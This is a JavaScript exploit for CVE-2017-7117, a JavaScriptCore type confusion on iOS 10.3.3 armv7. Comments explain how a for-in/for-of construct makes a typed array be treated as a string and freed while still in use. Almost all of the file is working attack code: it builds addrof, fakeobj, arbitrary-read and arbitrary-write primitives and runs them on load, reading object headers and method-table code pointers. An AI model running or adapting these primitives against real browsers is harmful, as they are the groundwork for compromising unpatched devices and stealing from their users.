// CVE-2017-7117 exploitation primitives on iOS 10.3.3 / armv7 (JSC 603.3.8).
//
// The bug: `for (var i in o) { for (i of [v]) {} o[i]; }` makes the bytecode
// generator emit op_get_direct_pname for o[i], which assumes `i` is a
// JSString.  `i` is really a typed array.  asString(i)->toIdentifier() then
// reads the JSString fields out of the JSUint32Array object:
//
//   JSString::m_value (offset 16, armv7) == JSArrayBufferView::m_vector (16)
//
// so the typed array's backing store is treated as a StringImpl.  With
// m_hashAndFlags = 0xb0 (atomic|symbol) it is adopted and ref'd as-is; when
// the Identifier dies the refcount hits zero and StringImpl::destroy()
// fastFree()s the backing store while the typed array still points at it.
//
// That gives a use-after-free of a 1 MB buffer.  A JS array with a butterfly
// of the same size reclaims it, and because the array stores EncodedJSValues
// (payload, tag) the dangling typed array can read and forge cell pointers:
// addrof, fakeobj, arbitrary read (fake StringImpl m_data8) and arbitrary
// write (fake JSUint32Array m_vector).
//
// No native helper and no address leak are needed to start.

var G = {};
G.out = [];
G.H = function (x) { return (x >>> 0).toString(16); };

// ---- the type confusion ----------------------------------------------------
// Must be inside a function so `i` is a local register; the inner for-of
// assigns the typed array to it while the outer for-in still has the
// op_get_direct_pname fast path.
function confuse(v, base) {
    for (var i in { xx: "" }) {
        for (i of [v]) { }
        base[i];
    }
}

// ---- stage 1: use-after-free + addrof -------------------------------------
// Returns { victim, big, found, ptr(obj) } or null if the butterfly did not
// land in the freed block.
G.addrofSetup = function (objects, markers) {
    var victim = new Uint32Array(262144);   // 1 MB backing store
    victim[0] = 0;      // fake StringImpl::m_refCount
    victim[1] = 0;      // fake StringImpl::m_length
    victim[2] = 0;      // fake StringImpl::m_data8
    victim[3] = 0xb0;   // fake StringImpl::m_hashAndFlags (atomic|symbol)
    confuse(victim, {});                    // frees victim's backing store

    var N = 131071;                          // butterfly = 8 + 8*N = 1 MB
    var big = new Array(N);
    big[N - 1] = 0;
    for (var k = 0; k < N; k++) {
        if (k & 1) big[k] = (k & 2) ? objects[1] : objects[0];
        else       big[k] = (k & 2) ? markers[1] : markers[0];
    }

    var i1 = -1, i2 = -1;
    for (var k = 0; k < victim.length; k++) {
        var v = victim[k];
        if (v === markers[0] && i1 < 0) i1 = k;
        else if (v === markers[1] && i2 < 0) i2 = k;
        if (i1 >= 0 && i2 >= 0) break;
    }
    if (i1 < 0 || i2 < 0) return null;

    // sanity: the payload must be followed by the CellTag word
    if (victim[i1 + 1] !== 0xffffffff || victim[i2 + 1] !== 0xffffffff) return null;
    if (victim[i1 + 3] !== 0xfffffffb || victim[i2 + 3] !== 0xfffffffb) return null;

    return {
        victim: victim,
        big: big,
        found: i1,
        obj0: victim[i1 + 2],
        obj1: victim[i2 + 2]
    };
};

// ---- stage 2: arbitrary read (fake StringImpl with a chosen m_data8) ------
G.readSetup = function () {
    var rd = new Uint32Array(1024);
    var box = [];
    var proxy = new Proxy({}, { get: function (t, k, r) { box.push(k); return 1; } });
    G._rd = rd;
    G._box = box;
    G._proxy = proxy;
    G.readBytes = function (addr, len) {
        if (len > 1024) len = 1024;
        rd[0] = 0x100;          // m_refCount (keep it alive)
        rd[1] = len;            // m_length
        rd[2] = addr >>> 0;     // m_data8
        rd[3] = 0x08;           // 8-bit, normal (not atomic), no cached hash
        box.length = 0;
        confuse(rd, proxy);
        if (!box.length) return null;
        var s = box[0];
        var a = new Array(len);
        for (var j = 0; j < len; j++) a[j] = s.charCodeAt(j) & 0xff;
        return a;
    };
    G.rd32 = function (addr) {
        var b = G.readBytes(addr, 4);
        if (!b) return null;
        return (b[0] | (b[1] << 8) | (b[2] << 16) | (b[3] << 24)) >>> 0;
    };
};

// ---- stage 3: fake typed array -> arbitrary write ------------------------
// pProbe is the address of `probe`'s backing store (found by reading the
// probe object header with the read primitive).  A fake JSUint32Array is
// built there, then a cell pointing at it is forged in big's butterfly.
G.buildFakeTA = function (s, probeAddr, headerBytes, targetAddr, fakeLength) {
    var w = function (i) {
        return (headerBytes[i] | (headerBytes[i + 1] << 8) |
                (headerBytes[i + 2] << 16) | (headerBytes[i + 3] << 24)) >>> 0;
    };
    var probe = s.probe;
    // cell header copied verbatim from a real Uint32Array
    probe[0] = w(0);                 // m_structureID
    probe[1] = w(4);                 // indexingType/type/flags/cellState
    probe[2] = 0;                    // m_butterfly
    probe[3] = 0;                    // padding
    probe[4] = targetAddr >>> 0;     // m_vector: where elements live
    probe[5] = fakeLength >>> 0;     // m_length
    probe[6] = w(24);                // m_mode
    // forge big[0] = <cell at probeAddr>
    s.victim[s.found] = probeAddr >>> 0;
    s.victim[s.found + 1] = 0xfffffffb;
    return s.big[0];
};

// ---- driver ---------------------------------------------------------------
G.run = function () {
    var out = G.out;
    var probe = new Uint32Array(64);
    probe[0] = 0x11112222;   // recognizable, but the real buffer fields are
    probe[1] = 0x33334444;   // rewritten below.
    var target = { foo: 0x1234 };

    var s = G.addrofSetup([probe, target], [0x5151, 0x5252]);
    if (!s) { out.push('addrof-setup=FAIL'); return out; }
    s.probe = probe;
    out.push('probe=' + G.H(s.obj0) + ' target=' + G.H(s.obj1));

    G.readSetup();

    // read the probe cell header (32 bytes)
    var hdr = G.readBytes(s.obj0, 32);
    if (!hdr) { out.push('read=FAIL'); return out; }
    out.push('hdr=' + hdr.map(function (x) { return ('0' + x.toString(16)).slice(-2); }).join(''));
    var w = function (i) { return (hdr[i] | (hdr[i+1] << 8) | (hdr[i+2] << 16) | (hdr[i+3] << 24)) >>> 0; };
    var probeBuf = w(16);          // m_vector
    out.push('probeBuf=' + G.H(probeBuf) + ' mode=' + G.H(w(24)));

    // arbitrary read check: read the target object's Structure pointer
    var tstruct = G.rd32(s.obj1);
    out.push('targetStruct=' + G.H(tstruct));

    // arbitrary write check: fake typed array over probe's own buffer
    var fake = G.buildFakeTA(s, probeBuf, hdr, (probeBuf + 0x80) >>> 0, 64);
    probe[0x20] = 0x41424344;
    out.push('fake0=' + G.H(fake[0]));
    fake[1] = 0xdeadbeef;
    out.push('writeCheck=' + G.H(probe[0x21]));

    // retarget the fake view at the target object and read it as words
    probe[4] = s.obj1;
    out.push('t0=' + G.H(fake[0]) + ' t1=' + G.H(fake[1]) +
             ' t2=' + G.H(fake[2]) + ' t3=' + G.H(fake[3]) + ' t4=' + G.H(fake[4]));

    // read the target's ClassInfo -> MethodTable -> code pointer
    var classInfo = G.rd32((tstruct + 44) >>> 0);
    var methodTable = G.rd32((classInfo + 12) >>> 0);
    var getOwnPropertySlot = G.rd32(methodTable);
    out.push('classInfo=' + G.H(classInfo) + ' methodTable=' + G.H(methodTable) +
             ' slot0=' + G.H(getOwnPropertySlot));
    return out;
};

if (typeof CVE7117_NOAUTO === 'undefined') {
    // plain runner: run and report through an exception
    throw new Error('RESULT ' + G.run().join(' | '));
}
